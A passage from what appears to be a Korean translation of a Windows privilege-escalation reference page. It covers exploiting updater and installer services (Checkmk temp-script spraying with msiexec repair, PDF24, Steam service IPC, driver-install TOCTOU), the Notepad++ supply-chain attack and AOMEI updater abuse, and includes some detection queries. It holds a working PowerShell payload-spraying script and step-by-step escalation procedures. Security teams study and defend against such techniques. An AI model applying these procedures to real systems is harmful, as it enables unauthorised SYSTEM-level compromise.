2. 짧은 **ASCII** `.cmd` 페이로드를 작성합니다(`Set-Content -Encoding Ascii` 또는 `cmd.exe` 리디렉션 사용. 배치 파일에 UTF-16 PowerShell 출력을 사용하지 마세요).
3. 후보 범위 전체에 `C:\Windows\Temp\cmk_all_<PID>_1.cmd`를 분산 생성하고 각 파일을 읽기 전용으로 표시합니다.
4. 캐시된 MSI의 복구를 트리거하여 권한이 높은 서비스가 임시 스크립트를 다시 만들고 실행하도록 합니다.<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

취약한 제품이 Windows Installer를 사용해 설치된 경우, 복구를 트리거하기 전에 `C:\Windows\Installer` 아래의 이름이 무작위처럼 보이는 캐시된 MSI를 제품 이름과 대응시키세요:<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

운영 참고 사항:
- `qwinsta`는 비대화형 WinRM 셸에서 `msiexec /fa`가 실패할 때 유용하며, 기존 데스크톱 세션이나 연결이 끊긴 세션이 복구를 올바르게 트리거할 수 있는지 파악하는 데 도움이 됩니다.<sup>[[7]](#references)</sup>
- 이 패턴은 **모든 사용자가 쓸 수 있는 위치에 임시 스크립트를 준비한 뒤 SYSTEM 권한으로 실행하는** 다른 엔드포인트 에이전트와 업데이트 프로그램에도 적용됩니다. 예측 가능한 파일 이름, 배타적 생성 의미 체계의 부재, 필요할 때 트리거할 수 있는 복구/업데이트 흐름을 점검하세요.

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>대화형 설치 프로그램 복구와 권한이 상승된 콘솔

PDF24 Creator 11.15.1은 MSI 복구와 관련된 별도의 위험을 보여 줍니다. 프린터 설치 사용자 지정 작업이 복구 중 SYSTEM 권한으로 화면에 보이는 콘솔을 시작할 수 있습니다. 공급업체는 이 동작을 해결하기 위해 11.15.2에서 MSI 설치 프로그램을 변경했습니다. 이전 제품 버전은 우선 조사할 단서일 뿐입니다. 등록되었거나 접근 가능한 MSI 패키지인지, 이 사용자가 복구를 시작할 수 있는지, 취약한 사용자 지정 작업과 로그 파일 지연이 있는지, 대화형 데스크톱에서 콘솔을 볼 수 있는지 확인하세요. 보고된 지연에는 `faxPrnInst.log`에 대한 oplock이 사용되었습니다. 일반적인 파일 쓰기 권한만으로 접근 조건이 충족되는 것은 아닙니다. 비대화형 셸, 접근할 수 없는 패키지 또는 패치된 설치 프로그램은 공격 흐름을 끊을 수 있습니다. 이 문제는 `AlwaysInstallElevated`에 의존하지 않으며, 예측 가능한 임시 스크립트를 바꿔치기하는 것과도 다릅니다.

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>취약한 업데이트 프로그램 검증을 통한 원격 공급망 하이재킹(WinGUp / Notepad++)

2025년 6월부터 2025년 12월까지, Notepad++ 업데이트 흐름의 호스팅 인프라를 침해한 공격자들은 선택한 피해자에게만 악성 매니페스트를 선별적으로 제공했습니다. 이전 WinGUp 기반 업데이트 프로그램은 업데이트의 진위 여부를 완전히 검증하지 않았기 때문에 악의적인 XML 응답을 통해 클라이언트를 공격자가 제어하는 URL로 리디렉션할 수 있었습니다. 클라이언트는 신뢰할 수 있는 인증서 체인과 다운로드한 설치 프로그램의 유효한 PE 서명을 모두 확인하지 않은 채 HTTPS 콘텐츠를 받아들였으므로, 피해자는 트로이 목마에 감염된 NSIS `update.exe`를 다운로드해 실행했습니다.<sup>[[12]](#references)[[13]](#references)</sup>

공격 흐름(로컬 익스플로잇 불필요):
1. **인프라 가로채기**: CDN/호스팅 인프라를 침해하고 업데이트 확인 요청에 응답해 악성 다운로드 URL을 가리키는 공격자 메타데이터를 제공합니다.
2. **트로이 목마가 삽입된 NSIS**: 설치 프로그램이 페이로드를 가져와 실행하고, 두 가지 실행 흐름을 악용합니다.
   - **서명된 바이너리 준비 및 사이드로딩**: 서명된 Bitdefender `BluetoothService.exe`를 함께 넣고, 검색 경로에 악성 `log.dll`을 배치합니다. 서명된 바이너리가 실행되면 Windows가 `log.dll`을 사이드로드하고, 이 DLL은 Chrysalis 백도어를 복호화해 리플렉티브 방식으로 로드합니다(정적 탐지를 어렵게 하기 위해 Warbird 보호와 API 해싱을 사용).
   - **스크립트를 이용한 셸코드 인젝션**: NSIS는 Win32 API(예: `EnumWindowStationsW`)를 사용해 셸코드를 인젝션하고 Cobalt Strike Beacon을 준비하는 컴파일된 Lua 스크립트를 실행합니다.<sup>[[12]](#references)</sup>

모든 자동 업데이트 프로그램에 적용할 보안 강화 및 탐지 지침:
- 다운로드한 설치 프로그램의 **인증서와 서명을 검증**하세요(공급업체 서명자를 고정하고 CN/인증서 체인이 일치하지 않으면 거부). 업데이트 매니페스트에도 서명하고(예: XMLDSig), 검증되지 않은 매니페스트 기반 리디렉션을 차단하세요.
- **자체 제공 서명 바이너리의 사이드로딩**을 다운로드 후 탐지의 기준점으로 삼으세요. 서명된 공급업체 EXE가 표준 설치 경로 밖의 DLL을 로드할 때(예: Bitdefender가 Temp/Downloads에서 `log.dll`을 로드하는 경우), 그리고 업데이트 프로그램이 공급업체 서명이 없는 설치 프로그램을 임시 폴더에 저장하거나 실행할 때 경보를 발생시키세요.
- 이 공격 흐름에서 관찰된 **악성코드별 아티팩트**를 모니터링하세요(일반적인 탐지 기준으로도 유용함). 뮤텍스 `Global\Jdhfv_1.0.1`, `%TEMP%`에 대한 비정상적인 `gup.exe` 쓰기, Lua 기반 셸코드 인젝션 단계가 이에 해당합니다.
- Notepad++는 v8.8.9부터 WinGUp을 강화하는 방식으로 대응했습니다. 반환되는 XML에 이제 서명(XMLDSig)이 적용되며, 최신 빌드는 전송 계층만 신뢰하는 대신 다운로드한 설치 프로그램의 인증서와 서명을 검증합니다.<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – Bitdefender 서명 EXE 사이드로딩 <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> Notepad++가 아닌 설치 프로그램 실행</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

이러한 패턴은 서명되지 않은 매니페스트를 허용하거나 설치 프로그램 서명자를 고정하지 않는 모든 업데이터에 적용됩니다. 네트워크 하이재킹 + 악성 설치 프로그램 + BYO 서명 사이드로딩은 “신뢰할 수 있는” 업데이트로 위장한 원격 코드 실행으로 이어집니다.

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>두 번째 업데이트 트리거로서의 알림 구성

업데이터는 별도의 원격 구성을 사용해 **콘텐츠를 준비하고 실행을 트리거**할 수 있습니다. 그러려면 구성이나 그 응답을 제어해야 하지만, 보고서에는 원본에 접근한 방법이 밝혀져 있지 않습니다. AOMEI 사례에서 `down_html.ini`는 아카이브 URL, 버전(`thrid`), MD5(`Val`)를 지정했습니다. 공격자는 버전을 올리고 URL과 이에 맞는 체크섬을 함께 변경했습니다. 이는 위에서 다룬 [메타데이터 신뢰 경계 실패](#2-hijacking-the-update-channel-to-run-code-as-system)입니다. 추가 실행 경로는 `Notifycfg.ini`였습니다. 이 파일은 `ABNotify.exe`가 WebView의 로컬 `file:///` URL을 통해 추출된 `upgrade-now.html`을 로드하도록 지시했습니다. 페이지는 자동으로 같은 디렉터리에 있는 실행 파일로 이동했고, WebView는 이를 시스템 셸에 전달했습니다. 자식 프로세스는 알림 프로세스의 권한을 상속했습니다. 그렇다고 해서 본질적으로 SYSTEM 권한으로 상승한 것은 아닙니다.<sup>[[17]](#references)[[18]](#references)</sup>

Google은 이 클라이언트의 일반적인 버전 검사를 우회하는, 35,000개 이상의 반복된 더미 섹션이 포함된 변조된 `Notifycfg.ini`도 보고했습니다. 이 보고서만으로는 일반적인 파서 우회가 입증되지 않습니다. 공격자는 5~10분 동안 원격 파일을 복원했으므로, 그 시간대에 폴링한 클라이언트만 변경된 구성을 받았습니다. 이 알림 채널에는 아카이브 실행이 필요하지 않은 별도의 [WebDAV/NTLM 유도 공격](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion)도 포함되어 있었습니다.<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>공유 메모리 부트스트랩을 통한 권한 있는 서비스 IPC 연결

명명된 파이프 열거에서 멈추지 마세요. SYSTEM 브로커는 연결 설정을 위해 접근 권한이 느슨한 명명된 **파일 매핑**을 노출한 다음, 익명 파이프 핸들을 요청 프로세스에 복제할 수 있습니다. 테스트된 Steam 설계에서는 `Global\SteamClientService_SharedMemFile`과 `Global\SteamClientService_SharedMemLock`이 클라이언트 PID/이벤트 핸드셰이크를 조정합니다. 서비스는 파이프 핸들 두 개를 반환하며, 이후 길이 접두사가 붙은 요청에는 `RunInterface`(`0x01`)가 사용됩니다. 매핑의 DACL은 모든 무결성 수준의 클라이언트를 허용했습니다. `steamclient64.dll`의 내부 `CSteamServiceWin32` 객체는 실용적인 클라이언트 역할을 했습니다. 빌드별 전역 변수를 확인하고 vtable 슬롯 0의 `Connect`를 호출한 다음, 핸드셰이크를 재구현하는 대신 인터페이스 맵을 사용하면 됩니다. IPC에 도달하는 것은 전제 조건일 뿐입니다. 권한 있는 핸들러의 신뢰 판단에 따라 권한 상승 여부가 결정됩니다.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>서명된 매니페스트가 오래된 실행 파일 허용 목록으로 확장됨

`IClientInstallUtils::AddInstallScriptToWhiteList`(슬롯 21)은 서명된 VDF의 `kvsignatures`를 검증하지만, 변경할 수 없는 파일 식별자가 아니라 **확장된 실행 파일 경로**를 기록합니다. `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`와 같은 서명된 `Run Process` 항목에 사용자 쓰기 권한이 있는 `%INSTALLDIR%`를 지정합니다. 해당 확장 경로에 대체 실행 파일을 배치한 다음, 허용 목록에 등록된 경로를 `Process 1`로 지정한 서명되지 않은 VDF를 사용해 `RunInstallScript`(슬롯 22)을 호출합니다. 항목은 서명된 스크립트가 실행된 뒤에도 서비스가 다시 시작될 때까지 유지됩니다. 보고된 구현에서는 SYSTEM으로 실행하기 전에 파일을 재검증하지 않습니다. 심어 둔 파일 이름을 선행 조건 범주에만 맞추지 말고 실제 서명된 항목과 일치시키세요. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>모듈 관리자 자식 프로세스가 직접 로드 서명 검사를 우회함

`IClientModuleManager::LoadModule`(슬롯 0)은 제공된 ID가 모듈 바이트의 CRC32와 일치하면 모듈 바이트를 받아들입니다. `CallFunctionAsync`(슬롯 3)에서 `flags & 8`을 사용하면 Valve 서명을 확인하는 직접 리플렉티브 로드 분기가 아니라 **자식 프로세스** 분기가 선택됩니다. 서비스는 `legacycompat\servicecall_<CRC>.dll`를 기록하고 설치 디렉터리에서 `legacycompat\steamservice.exe /runfunc ...`를 실행합니다. 해당 디렉터리에 사용자가 쓸 수 있다면, 후자의 경로에 실행 파일을 두고 CRC가 일치하는 임의의 임시 모듈을 로드한 다음 비트 3을 설정해 비동기 메서드를 호출하면 됩니다. 보고된 빌드에서는 자식 실행 파일과 디스크에 기록된 DLL이 인증되지 않았습니다. 모듈 자체가 작동하는 페이로드일 필요는 없습니다. SYSTEM 권한으로 실행되는 것은 대체된 자식 실행 파일입니다. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>권한 있는 드라이버 설치 전 카탈로그 구성원 확인

드라이버 설치 브로커의 경우, 카탈로그 검증이 **설치 프로그램에 전달되는 정확한 INF 파일**과 연결되는지 확인하세요. 보고된 `InstallVrLinkDongleDriver` 경로에서는 `WinVerifyTrust`가 카탈로그를 검증하고 `CryptCATAdminCalcHashFromFileHandle`은 호출자가 지정한 디렉터리에서 일치하는 파일을 *하나 이상* 찾습니다. 하지만 서비스는 이 INF가 의도된 카탈로그 구성원인지 확인하지 않은 채 `pnputil /add-driver ... /install`을 사용해 `netrtwlanuval.inf`를 실행합니다. 일반 디렉터리나 아키텍처별 디렉터리가 모두 허용됩니다. 따라서 서명된 카탈로그에 일치하는 파일이 하나라도 있으면, 권한 있는 설치 프로그램에 전달된 INF가 다르더라도 서비스의 허술한 검사를 통과할 수 있습니다. 이것만으로 Windows 드라이버 서명 정책을 무력화할 수 있다고 가정하지 마세요. 설치 성공 여부는 대체 패키지와 호스트 정책에 따라 달라집니다. <sup>[[19]](#references)[[20]](#references)</sup>

서비스는 `pnputil`이 INF를 열기 전에 검증 핸들을 해제하므로, 실행 파일 업데이트가 아닌 드라이버 설치 작업에서 [TOCTOU 간극](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk)이 발생합니다. oplock을 이용하면 검사와 설치 프로그램의 파일 열기 사이에 대체가 이루어지도록 타이밍을 맞출 수 있습니다. 동일한 IPC는 별도의 동의 전제 조건하에 [보안 데스크톱 입력 전달](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring) 기능도 제공합니다. <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [보안 권고 – Windows용 Netskope Client – 악성 서버를 통한 로컬 권한 상승(CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Netskope 보안 권고 NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – Netskope 플러그인](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – Netskope IPC 클라이언트/익스플로잇](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – ASUS DriverHub, MSI Center, Acer Control Centre 및 Razer Synapse 4 해킹](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – Checkmk 에이전트의 쓰기 가능한 파일을 통한 로컬 권한 상승](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk #16361 – Windows 에이전트의 권한 상승](https://checkmk.com/werk/16361)
- [10] [sensepost/bloatware-pwn PoC](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – 국가 지원 공격자의 Notepad++ 공급망 공격](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – 인프라 탈취 사고 업데이트](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – Windows용 Netskope Client의 CVE-2025-0309 수정 우회](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – Lenovo Vantage의 권한 상승 취약점 발견](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – MyReport Updater: gRPC에서 SYSTEM 권한까지](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine Threat Analysis Lab – AOMEI Backupper 공급망 침해](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google Threat Intelligence Group 및 Mandiant – 일시적인 공급망 변조 조사](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – 밸브 돌리기](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – 밸브 돌리기 PoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
